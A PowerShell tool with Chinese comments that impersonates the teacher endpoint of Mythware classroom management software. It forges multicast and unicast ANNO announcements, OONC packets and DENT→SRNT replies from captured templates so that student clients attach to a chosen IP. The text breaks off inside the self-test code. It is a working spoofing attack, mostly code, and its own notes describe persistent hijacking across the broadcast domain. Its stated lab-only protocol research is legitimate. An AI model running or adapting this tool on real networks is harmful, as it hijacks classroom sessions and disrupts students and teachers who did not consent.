<#
.SYNOPSIS
    极域(Mythware) 发现期「教师身份」冒充器：NT 组播 ANNO 抢占 + 可选 DENT→SRNT 代答。

.DESCRIPTION
    依据 captures/re-discovery.md 第四、五、六节的抓包事实：
      1. 教师用 72 字节 `ANNO` 向 225.2.2.1:5512 公告自己是谁：
         +0x00 标签、+0x08 角色（1=教师、0=学生）、+0x14 四字节 IPv4（网络序）。
      2. 学生把「教师 IP」当作可变会话状态（在 `MESS` 的 +0x0C 回显），
         这个值只可能来自组播公告，因此可以被一条更快、更频繁的假公告覆盖。
      3. 「在线学生表」由 `DENT`(40B) → `SRNT`(42B) 握手建立，同样只有陈述、没有认证。

    六种行为：
      A 公告  每 -IntervalMs 毫秒发一份 72 字节教师 ANNO，+0x14 = -AdvertiseIp。
              默认发往组播 225.2.2.1:5512；给了 -UnicastTarget 就同一拍再逐目标单播一份
              （学生端不校验目的地址，单播同样被当成教师公告，见下）。
      B 监听  同一个 socket 先 bind 再 join 组播组，收到的每一帧写进 CSV；
              命中「对方把我方当教师」的判据时在控制台打 [改挂] 行。
      C 代答  -DentReply 时另开 socket 绑 <BindIp>:4705，DENT → SRNT 回包并记账。
      D 只发  -NoListen：完全不 bind、不 join，只发包。任何机器上都能跑，
              观测交给 pktmon / 对端抓包（学生机上 5512 被 StudentMain 占着时用这个）。
      E 换口  -ListenPort <n>：监听端口可换，0 = 临时端口（只为拿收包统计，收不到组播）。
      F 双通道 -AlsoOonc：额外按 -OoncIntervalMs 发 44 字节 OONC 到 224.50.50.42:4705。

    行为 B 的 [改挂] 判据（两条，任一命中即打印）：
      * 收到 tag=ANNO 且 +0x08=0 —— 对方以「学生」角色在公告，说明它把我方当成了教师；
      * 收到 tag=MESS 且 +0x0C 等于本机冒充的 IP —— 对方把「教师是谁」存成了我方 IP。

    学生端收包行为（静态逆向，captures/re-discovery-spoof-static.md §5/§6/§9）：
      * 学生端 ANNO 处理函数在 0x417470 / 0x417610，收包 socket 绑的是 **0.0.0.0:5512**。
      * 收包后只做「源 IP == 自己 或 0 → 丢弃」的自过滤（0x41581A / 0x41747B），
        **不看目的地址** —— 因此把同一份 72 字节 ANNO 单播投到 <学生>:5512，
        与组播送达等效，而且不会污染整个广播域（这就是 -UnicastTarget 的依据）。
      * 也不校验 +0x18..+0x44 那一串疑似句柄字段（模板里照抄即可）。
      * +0x04 版本必须等于 endpoint+0x9C（实测 = 1）；tag 必须 == 0x4F4E4E41（'ANNO'）。
      * 结论：-AdvertiseIp 可以是任意 IPv4（不必是本机网段内的），脚本不做任何纠正。

    端口现实（2026-12-06 实测，务必知悉）：
      学生机上 StudentMain 同时占用 UDP 5512 与 4705，教师机上 TeacherMain 同理。
      因此「bind 0.0.0.0:5512」在真正的学生机上默认会 WSAEADDRINUSE —— 这不再算致命错误：
      给了 -ReuseAddr 就先设 SO_REUSEADDR 再 bind；仍失败就打印 BIND-FAILED 并降级为只发，
      exit code 仍是 0，CSV 的 Note 里写明 listen=degraded。要彻底避开就加 -NoListen。

    两种零副作用的只读跑法（审计判据，改代码时别破坏）：
      * -DryRun：不建 socket、不发包、不建日志文件与目录；只打印参数与报文 hex。
      * -Probe ：不建 socket、不发包、不建日志；bind/join 实测必须显式加 -ProbeSend。
      两条都由脚本内的 StatSock/StatSend/StatFile 计数器自证（输出 DRYRUN-*/PROBE-* 行）。

    风险（务必知悉）：
      * 这是「持续挟持」而不是测量：学生一旦改挂，恢复要靠它自己重新发现，
        实测环境里往往需要重启 StudentMain。
      * 组播公告覆盖整个广播域，不只目标学生。
      * -DentReply 需要独占 UDP 4705；学生机上 StudentMain 自己就绑着 4705，
        两者共存会绑定失败。本脚本按非致命处理：中文提示后继续只做公告。
      * -ReuseAddr 成功抢到 5512 时，报文分发由 Windows 决定（后绑者可能收走单播），
        StudentMain 那边的收包会受影响 —— 这是「抢端口」的固有代价，不是 bug。

.PARAMETER AdvertiseIp
    冒充成哪个 IP 写进 ANNO +0x14。默认自动取本机主 IPv4（UDP connect 选路结果，不发包）。

.PARAMETER Group
    组播组，默认 225.2.2.1（教师 ANNO 的实测目的地）。

.PARAMETER Port
    组播端口，默认 5512。

.PARAMETER IntervalMs
    公告间隔毫秒，默认 250（实测教师约 2.6 次/秒 ≈ 385 ms，250 ms 更快，抢占更稳）。

.PARAMETER Seconds
    运行时长秒，默认 60，硬上限 300（超过按 300 执行）。

.PARAMETER BindIp
    绑定地址，默认 0.0.0.0（-DentReply 的 4705 也用它）。

.PARAMETER DentReply
    开启 DENT → SRNT 应答。

.PARAMETER NoListen
    只发包：完全不 bind、不 join 组播，也就不做收包统计与 [改挂] 判定。
    学生机上 5512 被 StudentMain 占着时用这个，任何机器都跑得起来。

.PARAMETER ListenPort
    监听端口，默认 -1 = 跟随 -Port（5512）。给 0 = 绑临时端口（拿得到收包统计，
    但收不到 225.2.2.1:5512 的组播）；给别的值同理，只用于避开被占的端口。

.PARAMETER ReuseAddr
    bind 前设置 SO_REUSEADDR，并保持「先 bind 后 join」。用于在被 StudentMain/TeacherMain
    占着 5512 的机器上抢一个可用的绑定。

.PARAMETER AlsoOonc
    额外向 224.50.50.42:4705 周期发送 44 字节 OONC（心跳式教师 IP 公告），
    +0x1C 换成 -AdvertiseIp。

.PARAMETER OoncIntervalMs
    OONC 的发送间隔毫秒，默认 250。

.PARAMETER Probe
    只做本地「只读」探测并打印（本机 IPv4、默认 AdvertiseIp、到组播组的选路、端口占用），
    不建 socket、不发包、不建日志、不建任何文件。要真做 bind/join 实测请显式加 -ProbeSend。

.PARAMETER ProbeSend
    配合 -Probe 使用：额外跑「bind 5512（两种模式）、bind 4705、join 组播」这些**要建 socket**
    的主动检查；join 会向链路发出一次 IGMP 成员报告。不加它时 -Probe 全程只读。

.PARAMETER UnicastTarget
    单播注入目标，可写多个（-UnicastTarget 192.168.100.165 -UnicastTarget .198，
    也可以逗号分隔）。每个 IntervalMs 给每个目标单播一份同样的 72 字节 ANNO。

.PARAMETER UnicastPort
    单播目的端口，默认 5512（学生端 socket 就绑在这个端口）。

.PARAMETER NoMulticast
    关掉组播发送（含 OONC），只做单播注入。监听/join 不受影响（那是 -NoListen 的事）。

.PARAMETER DryRun
    只打印参数与报文 hex（72B ANNO、44B OONC，以及仅供对拍的 112B CANC 抓包原文）；
    不建 socket、不发包、不建日志文件与目录。默认 AdvertiseIp 用路由表推算，不做 UDP connect。

.PARAMETER LogPath
    CSV 日志路径，默认 .\discovery_spoof_logs\<yyyyMMdd-HHmmss>.csv（目录自建）。

.PARAMETER SelfTest
    用固定 AdvertiseIp=192.168.100.108 构造 ANNO / SRNT / OONC，与抓包原文逐字节比对。
    一致 exit 0；不一致打印首个差异字节并 exit 1。

.EXAMPLE
    .\discovery_spoof.ps1 -SelfTest

.EXAMPLE
    .\discovery_spoof.ps1 -Probe

.EXAMPLE
    .\discovery_spoof.ps1 -DryRun -AdvertiseIp 192.168.100.222

.EXAMPLE
    # 学生机上最稳的跑法：只发不听，绕开 5512 被 StudentMain 占用
    .\discovery_spoof.ps1 -NoListen -AdvertiseIp 192.168.100.222 -Seconds 120

.EXAMPLE
    # 想抢 5512 的绑定（可能影响同机 StudentMain 收包），并同时发 OONC
    .\discovery_spoof.ps1 -ReuseAddr -AlsoOonc -AdvertiseIp 192.168.100.222 -Seconds 120

.EXAMPLE
    .\discovery_spoof.ps1 -AdvertiseIp 192.168.100.222 -Seconds 120 -DentReply

.NOTES
    仅用于自有实验室（教师 192.168.100.108 / 学生 .165 /.198）的协议验证。
    纯 Windows PowerShell 5.1 自带能力：不依赖 Python、不写注册表/计划任务/服务。
#>
[CmdletBinding()]
param(
    [string]$AdvertiseIp = '',
    [string]$Group       = '225.2.2.1',
    [int]$Port           = 5512,
    [int]$IntervalMs     = 250,
    [int]$Seconds        = 60,
    [string]$BindIp      = '0.0.0.0',
    [switch]$DentReply,

    # 只发不听：不 bind、不 join。学生机上 5512 被 StudentMain 占着时的首选。
    [switch]$NoListen,
    # 监听端口：-1 = 跟随 -Port；0 = 临时端口；其它值 = 指定端口。
    [int]$ListenPort     = -1,
    # bind 前设置 SO_REUSEADDR（先 bind 后 join），用来抢被占用的 5512。
    [switch]$ReuseAddr,
    # 额外发 OONC 到 224.50.50.42:4705。
    [switch]$AlsoOonc,
    [int]$OoncIntervalMs = 250,
    # 只做本地能力探测。
    [switch]$Probe,
    # 配合 -Probe：把需要建 socket 的 bind/join 主动检查也跑一遍（join 会发一次 IGMP）。
    [switch]$ProbeSend,

    # 单播注入目标（可重复 / 逗号分隔）。给了就同一拍给每个目标单播一份 ANNO。
    [string[]]$UnicastTarget = @(),
    [int]$UnicastPort       = 5512,
    # 关掉组播发送（含 OONC），只做单播注入。监听/join 不受影响。
    [switch]$NoMulticast,

    [switch]$DryRun,
    [string]$LogPath     = '',
    [switch]$SelfTest,

    # 仅调试/自检用：把 DENT 的回包改发到「DENT 的源端口」而不是固定的 4705。
    # 真实教师是发往 <学生IP>:4705（captures/re-discovery.md §6.3），默认保持真实行为。
    [switch]$DentReplyToSourcePort
)

$ErrorActionPreference = 'Stop'

# ================================================================ 行为计数（可自检）
# 「-DryRun / -Probe 不建 socket、不发包、不建文件」不靠文字承诺，靠这三个计数器：
# 全脚本的 socket 创建、发包、日志文件创建都必须经过下面 4 个 New-Spoof*/Send-Spoof* 包装，
# 因此计数为 0 ⇔ 这些系统调用一次都没走过。验收脚本另用源码扫描校验「没有绕过包装的裸创建点」，
# 并对计数器做正向对照（-ProbeSend 与实跑必须 > 0），避免「计数器本身是死的」。
$script:StatSock  = 0        # 已创建的 socket 数（Socket + UdpClient）
$script:StatSend  = 0        # 已发出的 UDP 报文数
$script:StatFile  = 0        # 已创建的日志文件数
$script:StatSockSites = @()  # 创建点标签，排障用
$script:StatFileSites = @()

# ================================================================ 小工具

# ---- 唯一的 socket / 发包 / 文件创建入口（计数器与静态扫描都盯这里） ----------

function New-SpoofSocket {
    param([System.Net.Sockets.AddressFamily]$Family, [System.Net.Sockets.SocketType]$Kind,
          [System.Net.Sockets.ProtocolType]$Proto, [string]$Site = '?')
    $script:StatSock++
    $script:StatSockSites += $Site
    return [System.Net.Sockets.Socket]::new($Family, $Kind, $Proto)
}

function New-SpoofUdpClient {
    param([string]$Site = '?')
    $script:StatSock++
    $script:StatSockSites += $Site
    return [System.Net.Sockets.UdpClient]::new()
}

function Send-SpoofDatagram {
    param($Client, [byte[]]$Bytes, [System.Net.IPEndPoint]$Endpoint)
    $script:StatSend++
    return $Client.Send($Bytes, $Bytes.Length, $Endpoint)
}

function New-SpoofLogWriter {
    param([string]$Dir, [string]$Path)
    $script:StatFile++
    $script:StatFileSites += $Path
    [void][System.IO.Directory]::CreateDirectory($Dir)
    $enc = [System.Text.UTF8Encoding]::new($true)
    $w = [System.IO.StreamWriter]::new($Path, $false, $enc)
    $w.AutoFlush = $true
    return $w
}

function Convert-HexToBytes {
    param([string]$Hex)
    $h = ($Hex -replace '[^0-9a-fA-F]', '')
    if ($h.Length % 2 -ne 0) { throw "hex 字符串长度不是偶数：$Hex" }
    $n = [int]($h.Length / 2)
    $b = New-Object byte[] $n
    for ($i = 0; $i -lt $n; $i++) { $b[$i] = [Convert]::ToByte($h.Substring($i * 2, 2), 16) }
    return ,$b
}

function ConvertTo-HexString {
    param([byte[]]$Bytes)
    if ($null -eq $Bytes) { return '' }
    $sb = New-Object System.Text.StringBuilder
    foreach ($b in $Bytes) { [void]$sb.Append($b.ToString('x2')) }
    return $sb.ToString()
}

# 取报文里某一段的十六进制（按报文字节顺序，不做小端转值）
# 未 bind 的 socket 在首次 Send 后 LocalEndPoint 的地址仍是 0.0.0.0，
# 日志里要显示成真实出口 IP，所以在这里补一次。
function Format-TxSrc {
    param($Ep, [string]$FallbackIp)
    if ($null -eq $Ep) { return '' }
    $a = $Ep.Address
    if ($null -eq $a -or $a.Equals([System.Net.IPAddress]::Any) -or $a.Equals([System.Net.IPAddress]::IPv6Any)) {
        return ('{0}:{1}' -f $FallbackIp, $Ep.Port)
    }
    return ('{0}:{1}' -f $a.ToString(), $Ep.Port)
}
function Get-FieldHex {
    param([byte[]]$Bytes, [int]$Offset, [int]$Length)
    if ($null -eq $Bytes) { return '' }
    if ($Bytes.Length -lt ($Offset + $Length)) { return '' }
    $tmp = New-Object byte[] $Length
    [Array]::Copy($Bytes, $Offset, $tmp, 0, $Length)
    return (ConvertTo-HexString $tmp)
}

function Format-HexDump {
    param([byte[]]$Bytes)
    $lines = @()
    for ($off = 0; $off -lt $Bytes.Length; $off += 16) {
        $cnt = [Math]::Min(16, $Bytes.Length - $off)
        $parts = @()
        for ($i = 0; $i -lt $cnt; $i++) { $parts += $Bytes[$off + $i].ToString('x2') }
        $lines += ('{0:x4}  {1}' -f $off, ($parts -join ' '))
    }
    return $lines
}

function ConvertTo-Ipv4Bytes {
    param([string]$Ip)
    $a = [System.Net.IPAddress]::Parse($Ip.Trim())
    if ($a.AddressFamily -ne [System.Net.Sockets.AddressFamily]::InterNetwork) { throw "只支持 IPv4：$Ip" }
    return ,$a.GetAddressBytes()
}

# 自动判定本机主 IPv4：先用一次 UDP connect 让内核选出口接口（UDP connect 不发任何报文），
# 失败再退回主机名解析。
function Get-PrimaryIpv4 {
    param([string]$ProbeHost = '225.2.2.1', [int]$ProbePort = 5512)

    try {
        $sock = New-SpoofSocket -Family ([System.Net.Sockets.AddressFamily]::InterNetwork) `
                                -Kind ([System.Net.Sockets.SocketType]::Dgram) `
                                -Proto ([System.Net.Sockets.ProtocolType]::Udp) `
                                -Site 'Get-PrimaryIpv4'
        try {
            $sock.Connect([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($ProbeHost), $ProbePort))
            $lep = $sock.LocalEndPoint
            if ($null -ne $lep -and $null -ne $lep.Address) {
                $a = $lep.Address
                if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                    -not [System.Net.IPAddress]::IsLoopback($a) -and
                    -not $a.Equals([System.Net.IPAddress]::Any)) {
                    return $a.ToString()
                }
            }
        } finally { $sock.Close() }
    } catch { }

    try {
        foreach ($a in [System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName())) {
            if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                -not [System.Net.IPAddress]::IsLoopback($a)) {
                return $a.ToString()
            }
        }
    } catch { }

    throw '无法自动判定本机 IPv4，请显式指定 -AdvertiseIp'
}

# ---- 不建 socket 的本机主 IPv4 判定（-DryRun / -Probe 专用） -----------------------
# 只用只读 CIM/网卡枚举：查路由表做「最长前缀 → 最低度量」选路，复刻内核为「发往 <组播组>」
# 选出口网卡的结果，但**不创建任何 socket**（Get-PrimaryIpv4 用 UDP connect 选路，只能给实跑用）。
# 多默认路由的机器上二者可能不一致，验收脚本用「干跑预测值 vs 实跑 CSV 里的 Src」交叉验证。

function Test-IpInPrefix {
    param([byte[]]$Target, [string]$Prefix)
    $p = $Prefix -split '/'
    if ($p.Count -ne 2) { return $false }
    $len = 0
    if (-not [int]::TryParse($p[1], [ref]$len)) { return $false }
    if ($len -lt 0 -or $len -gt 32) { return $false }
    $nb = [System.Net.IPAddress]::Parse($p[0]).GetAddressBytes()
    $full = [int][Math]::Floor($len / 8)
    for ($i = 0; $i -lt $full; $i++) { if ($Target[$i] -ne $nb[$i]) { return $false } }
    $rem = $len % 8
    if ($rem -ne 0) {
        $m = [byte](([int](0xFF -shl (8 - $rem))) -band 0xFF)
        if (($Target[$full] -band $m) -ne ($nb[$full] -band $m)) { return $false }
    }
    return $true
}

# 返回「能覆盖 ProbeHost 的所有 (路由, 出口 IPv4)」按内核选路偏好排序的候选表
function Get-SourceCandidates {
    param([string]$ProbeHost = '225.2.2.1')
    $out = @()
    try {
        $target = [System.Net.IPAddress]::Parse($ProbeHost).GetAddressBytes()
    } catch { return @() }
    $im = @{}
    try {
        foreach ($i in @(Get-NetIPInterface -AddressFamily IPv4 -ErrorAction Stop)) {
            $im[[int]$i.InterfaceIndex] = [int]$i.InterfaceMetric
        }
    } catch { }
    try {
        foreach ($r in @(Get-NetRoute -AddressFamily IPv4 -ErrorAction Stop)) {
            if (-not (Test-IpInPrefix -Target $target -Prefix $r.DestinationPrefix)) { continue }
            $len = [int](($r.DestinationPrefix -split '/')[1])
            $ifx = [int]$r.InterfaceIndex
            $ip = ''
            try {
                $a = @(Get-NetIPAddress -InterfaceIndex $ifx -AddressFamily IPv4 -ErrorAction Stop |
                       Where-Object { $_.IPAddress -ne '127.0.0.1' -and $_.IPAddress -notlike '169.254.*' } |
                       Select-Object -First 1)
                if ($a.Count -gt 0) { $ip = $a[0].IPAddress }
            } catch { }
            if (-not $ip) { continue }
            $ifm = 9999
            if ($im.ContainsKey($ifx)) { $ifm = [int]$im[$ifx] }
            $out += [pscustomobject]@{
                Len = $len
                Tot = ([int]$r.RouteMetric + $ifm)
                Ifm = $ifm
                Ifx = $ifx
                Ip  = $ip
                Pfx = $r.DestinationPrefix
            }
        }
    } catch { }
    if ($out.Count -gt 0) {
        $out = @($out | Sort-Object -Property `
            @{Expression = { $_.Len }; Descending = $true},
            @{Expression = { $_.Tot }; Descending = $false},
            @{Expression = { $_.Ifm }; Descending = $false},
            @{Expression = { $_.Ifx }; Descending = $false})
    }
    return $out
}

function Get-PrimaryIpv4NoSocket {
    param([string]$ProbeHost = '225.2.2.1')
    $cand = @(Get-SourceCandidates -ProbeHost $ProbeHost)
    if ($cand.Count -gt 0) {
        return [pscustomobject]@{
            Ip  = $cand[0].Ip
            Via = ('路由表推算：pfx={0} if={1} metric={2}' -f $cand[0].Pfx, $cand[0].Ifx, $cand[0].Tot)
        }
    }
    # 路由表不可用时的兜底：网卡枚举第一块 Up 的非环回 IPv4
    try {
        foreach ($ni in @([System.Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces())) {
            if ($ni.OperationalStatus -ne [System.Net.NetworkInformation.OperationalStatus]::Up) { continue }
            if ($ni.NetworkInterfaceType -eq [System.Net.NetworkInformation.NetworkInterfaceType]::Loopback) { continue }
            foreach ($ua in @($ni.GetIPProperties().UnicastAddresses)) {
                $ad = $ua.Address
                if ($ad.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                    -not [System.Net.IPAddress]::IsLoopback($ad)) {
                    return [pscustomobject]@{ Ip = $ad.ToString(); Via = ('网卡枚举：' + $ni.Name) }
                }
            }
        }
    } catch { }
    return $null
}

function ConvertTo-CsvField {
    param([string]$s)
    if ($null -eq $s) { return '' }
    if ($s -match '[",\r\n]') { return '"' + ($s -replace '"', '""') + '"' }
    return $s
}

# 读上面某一段（+0x08 / +0x0C / +0x14 / +0x20）时，按报文实际长度留空
function Write-LogRow {
    param(
        [string]$Kind,
        [string]$Src,
        [string]$Dst,
        [byte[]]$Bytes,
        [string]$Note
    )
    if ($null -eq $script:LogWriter) { return }
    $len = 0
    if ($null -ne $Bytes) { $len = $Bytes.Length }
    $tag = ''
    if ($null -ne $Bytes -and $Bytes.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($Bytes, 0, 4) }

    $cells = @(
        (Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'),
        $Kind,
        $Src,
        $Dst,
        $len.ToString(),
        $tag,
        (Get-FieldHex $Bytes 0x08 4),
        (Get-FieldHex $Bytes 0x0C 4),
        (Get-FieldHex $Bytes 0x14 4),
        (Get-FieldHex $Bytes 0x20 4),
        $Note
    )
    $line = (($cells | ForEach-Object { ConvertTo-CsvField $_ }) -join ',')
    try { $script:LogWriter.WriteLine($line) } catch { }
}

function New-AnnoPacket {
    param([byte[]]$AdvertiseIpBytes)
    if ($AdvertiseIpBytes.Length -ne 4) { throw 'AdvertiseIp 必须是 4 字节 IPv4' }
    $pkt = New-Object byte[] $script:ANNO_LEN
    [Array]::Copy($script:ANNO_TEMPLATE, 0, $pkt, 0, $script:ANNO_LEN)
    [Array]::Copy($AdvertiseIpBytes, 0, $pkt, 0x14, 4)   # 唯一随动字段：教师 IP
    return ,$pkt
}

function New-OoncPacket {
    param([byte[]]$AdvertiseIpBytes)
    if ($AdvertiseIpBytes.Length -ne 4) { throw 'AdvertiseIp 必须是 4 字节 IPv4' }
    $pkt = New-Object byte[] $script:OONC_LEN
    [Array]::Copy($script:OONC_TEMPLATE, 0, $pkt, 0, $script:OONC_LEN)
    [Array]::Copy($AdvertiseIpBytes, 0, $pkt, 0x1C, 4)   # +0x1C = 教师 IP
    return ,$pkt
}

function New-SrntPacket {
    param([byte[]]$Guid, [byte[]]$CounterBytes)
    $pkt = New-Object byte[] $script:SRNT_LEN
    [Array]::Copy($script:SRNT_TEMPLATE, 0, $pkt, 0, $script:SRNT_LEN)
    if ($null -ne $Guid -and $Guid.Length -eq 16) { [Array]::Copy($Guid, 0, $pkt, 0x0C, 16) }
    if ($null -ne $CounterBytes -and $CounterBytes.Length -eq 4) { [Array]::Copy($CounterBytes, 0, $pkt, 0x1C, 4) }
    return ,$pkt
}

function Show-FirstDiff {
    param([string]$Mine, [string]$Ref, [string]$Label)
    $n = [int]([Math]::Min($Mine.Length, $Ref.Length) / 2)
    for ($i = 0; $i -lt $n; $i++) {
        $m = $Mine.Substring($i * 2, 2)
        $r = $Ref.Substring($i * 2, 2)
        if ($m -ne $r) {
            Write-Host ("[FAIL] {0} 首个差异在字节 0x{1:X2} (offset {1})：mine={2} ref={3}" -f $Label, $i, $m, $r) -ForegroundColor Red
            return
        }
    }
    if ($Mine.Length -ne $Ref.Length) {
        Write-Host ("[FAIL] {0} 长度不同：mine={1} 字节 ref={2} 字节" -f $Label, ($Mine.Length / 2), ($Ref.Length / 2)) -ForegroundColor Red
        return
    }
    Write-Host ("[FAIL] {0} 内容相同但被判为不一致（内部错误）" -f $Label) -ForegroundColor Red
}

function Write-Suspect {
    param([string]$Src, [string]$Tag, [int]$Len, [string]$Hex08, [string]$Hex14, [string]$Why)
    Write-Host ("[改挂] {0}  {1,-22} {2} {3,3}B  Off08={4} Off14={5}  {6}" -f (Get-Date -Format 'HH:mm:ss.fff'), $Src, $Tag, $Len, $Hex08, $Hex14, $Why) -ForegroundColor Magenta
}

# ---- 探测用：试 bind / 试 join / 查端口占用 / 列本机 IPv4 -------------------------

function Test-UdpBind {
    param([string]$Ip, [int]$Port, [bool]$Reuse)
    $s = New-SpoofUdpClient -Site ('Test-UdpBind ' + $Ip + ':' + $Port)
    try {
        if ($Reuse) {
            $s.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::ReuseAddress, $true)
        }
        $s.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($Ip), $Port))
        return @{ Ok = $true; Msg = 'OK' }
    } catch {
        return @{ Ok = $false; Msg = $_.Exception.Message }
    } finally {
        try { $s.Close() } catch { }
    }
}

function Test-MulticastJoin {
    param([string]$Group)
    $s = New-SpoofUdpClient -Site 'Test-MulticastJoin'
    try {
        # 绑临时端口即可验证「能不能发出 IGMP 加入」，不用占 5512
        $s.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0))
        $s.JoinMulticastGroup([System.Net.IPAddress]::Parse($Group))
        return @{ Ok = $true; Msg = 'OK' }
    } catch {
        return @{ Ok = $false; Msg = $_.Exception.Message }
    } finally {
        try { $s.Close() } catch { }
    }
}

# 主动检查集合（要建 socket、join 会发一次 IGMP）：只在 -ProbeSend 时由 -Probe 调用。
# 单独成函数，是为了让 -Probe 的只读分支里不出现任何 socket 字样（可被静态扫描证明）。
function Invoke-ProbeSendChecks {
    param([string]$Group, [int]$Port)
    return @{
        BindNoReuse = (Test-UdpBind -Ip '0.0.0.0' -Port $Port -Reuse $false)
        BindReuse   = (Test-UdpBind -Ip '0.0.0.0' -Port $Port -Reuse $true)
        Bind4705    = (Test-UdpBind -Ip '0.0.0.0' -Port $script:DENT_PORT -Reuse $false)
        JoinGroup   = (Test-MulticastJoin -Group $Group)
    }
}

function Get-UdpPortOwner {
    param([int]$Port)
    # ① NetTCPIP 模块：注意 -LocalPort 查不到会抛「找不到对象」，所以先全量再筛
    try {
        $eps = @(Get-NetUDPEndpoint -ErrorAction Stop | Where-Object { $_.LocalPort -eq $Port })
        if ($eps.Count -eq 0) { return '无' }
        $outs = @()
        foreach ($e in $eps) {
            $procId = $e.OwningProcess
            $nm = '?'
            try { $nm = (Get-Process -Id $procId -ErrorAction Stop).ProcessName } catch { }
            $outs += ('{0}(pid {1}) @{2}' -f $nm, $procId, $e.LocalAddress)
        }
        return ($outs -join '; ')
    } catch { }

    # ② netstat 兜底（NetTCPIP 模块不可用时）
    try {
        $pat = ':' + $Port + '\s'
        $lines = @(netstat -ano -p UDP 2>$null | Select-String -Pattern $pat)
        if ($lines.Count -eq 0) { return '无' }
        $outs = @()
        foreach ($l in $lines) {
            $t = @($l.ToString().Trim() -split '\s+')
            if ($t.Count -ge 4) {
                $procId = $t[$t.Count - 1]
                $nm = '?'
                try { $nm = (Get-Process -Id ([int]$procId) -ErrorAction Stop).ProcessName } catch { }
                $outs += ('{0}(pid {1}) @{2}' -f $nm, $procId, $t[1])
            }
        }
        return ($outs -join '; ')
    } catch { }

    return '(查询失败：NetTCPIP 与 netstat 都不可用)'
}

function Get-LocalIpv4List {
    # ① 先走 CIM（纯只读、不碰 WinSock）—— -Probe 的只读承诺靠这一点成立
    $list = @()
    try {
        foreach ($na in @(Get-NetIPAddress -AddressFamily IPv4 -ErrorAction Stop)) { $list += $na.IPAddress }
    } catch { }
    # ② 只有 CIM 完全不可用时才退回 DNS 解析（该路径由 .NET 内部实现，可能自建 socket，故置于兜底）
    if ($list.Count -eq 0) {
        try {
            foreach ($a in [System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName())) {
                if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork) { $list += $a.ToString() }
            }
        } catch { }
    }
    return @($list | Where-Object { $_ -ne '127.0.0.1' } | Select-Object -Unique)
}

# ================================================================ 常量与模板

$script:ANNO_LEN  = 72
$script:SRNT_LEN  = 42
$script:DENT_LEN  = 40
$script:OONC_LEN  = 44
$script:DENT_PORT = 4705

# 教师 ANNO 72 字节抓包原文（captures/re-discovery.md §4.1，+0x14 = 192.168.100.108）
$script:REF_ANNO_HEX = '414e4e4f01000000010000000000000000000000c0a8646c685e1900000000000000000001000000f85c1900747a2206ca010d009c5c1900d05e190076f07b6f03000080ec145500'

# SRNT 42 字节抓包原文（§6.3，GUID=aa3a8dbe…、计数 0x1097）
$script:REF_SRNT_HEX = '53524e54000001000e000000aa3a8dbe2b906645908ea29526218540971000000100000000000000871b'

# OONC 44 字节抓包原文（§5.2，+0x1C = 192.168.100.108；同一 GUID 与同期 CANC 相同）
$script:REF_OONC_HEX = '4f4f4e430000010010000000196d6af9295bb946ab958a143ecddc26c0a8646c0100000001000000841b0000'

# CANC 112 字节抓包原文（captures/discover_other_tags.txt，x476，.108:59221 → 224.50.50.42:4705）
# 本工具**不构造也不发送** CANC，这一份只在 -DryRun 里打印出来供对拍与文档交叉核对。
$script:REF_CANC_HEX = '43414e430000010054000000196d6af9295bb946ab958a143ecddc2601000400c0a8646c01000000010000006a007300000000001b0000000700000000000000500000003c00000000003500300030003100000000000000000000000000000000000000000000000000000000000000'

$script:ANNO_TEMPLATE = Convert-HexToBytes $script:REF_ANNO_HEX
$script:SRNT_TEMPLATE = Convert-HexToBytes $script:REF_SRNT_HEX
$script:OONC_TEMPLATE = Convert-HexToBytes $script:REF_OONC_HEX
$script:CANC_REF      = Convert-HexToBytes $script:REF_CANC_HEX

if ($script:ANNO_TEMPLATE.Length -ne $script:ANNO_LEN) { throw "内部错误：ANNO 模板 $($script:ANNO_TEMPLATE.Length) 字节，应为 72" }
if ($script:SRNT_TEMPLATE.Length -ne $script:SRNT_LEN) { throw "内部错误：SRNT 模板 $($script:SRNT_TEMPLATE.Length) 字节，应为 42" }
if ($script:OONC_TEMPLATE.Length -ne $script:OONC_LEN) { throw "内部错误：OONC 模板 $($script:OONC_TEMPLATE.Length) 字节，应为 44" }
if ($script:CANC_REF.Length -ne 112) { throw "内部错误：CANC 参考 $($script:CANC_REF.Length) 字节，应为 112" }

# 把 SRNT 模板里的 GUID(+0x0C,16) 与计数(+0x1C,4) 清零，变成待填充模板
for ($i = 0; $i -lt 16; $i++) { $script:SRNT_TEMPLATE[0x0C + $i] = 0 }
for ($i = 0; $i -lt  4; $i++) { $script:SRNT_TEMPLATE[0x1C + $i] = 0 }

$script:LogWriter = $null

# ================================================================ 自检

if ($SelfTest) {
    $testIp = '192.168.100.108'
    $ok = $true

    # --- ANNO
    $anno = New-AnnoPacket (ConvertTo-Ipv4Bytes $testIp)
    $mine = ConvertTo-HexString $anno
    $ref  = $script:REF_ANNO_HEX.ToLower()
    Write-Host ("[info] ANNO 自检：AdvertiseIp={0}，构造 {1} 字节" -f $testIp, $anno.Length)
    if ($mine -eq $ref) {
        Write-Host '[ok] ANNO 与抓包原文逐字节一致' -ForegroundColor Green
        Write-Host ("ANNO-HEX={0}" -f $mine)
    } else {
        $ok = $false
        Show-FirstDiff -Mine $mine -Ref $ref -Label 'ANNO'
    }

    # --- SRNT（同 GUID、计数 0x1097）
    $guid = Convert-HexToBytes 'aa3a8dbe2b906645908ea29526218540'
    $cnt  = Convert-HexToBytes '97100000'
    $srnt = New-SrntPacket -Guid $guid -CounterBytes $cnt
    $mine2 = ConvertTo-HexString $srnt
    $ref2  = $script:REF_SRNT_HEX.ToLower()
    Write-Host ("[info] SRNT 自检：构造 {0} 字节" -f $srnt.Length)
    if ($mine2 -eq $ref2) {
        Write-Host '[ok] SRNT 与抓包原文逐字节一致' -ForegroundColor Green
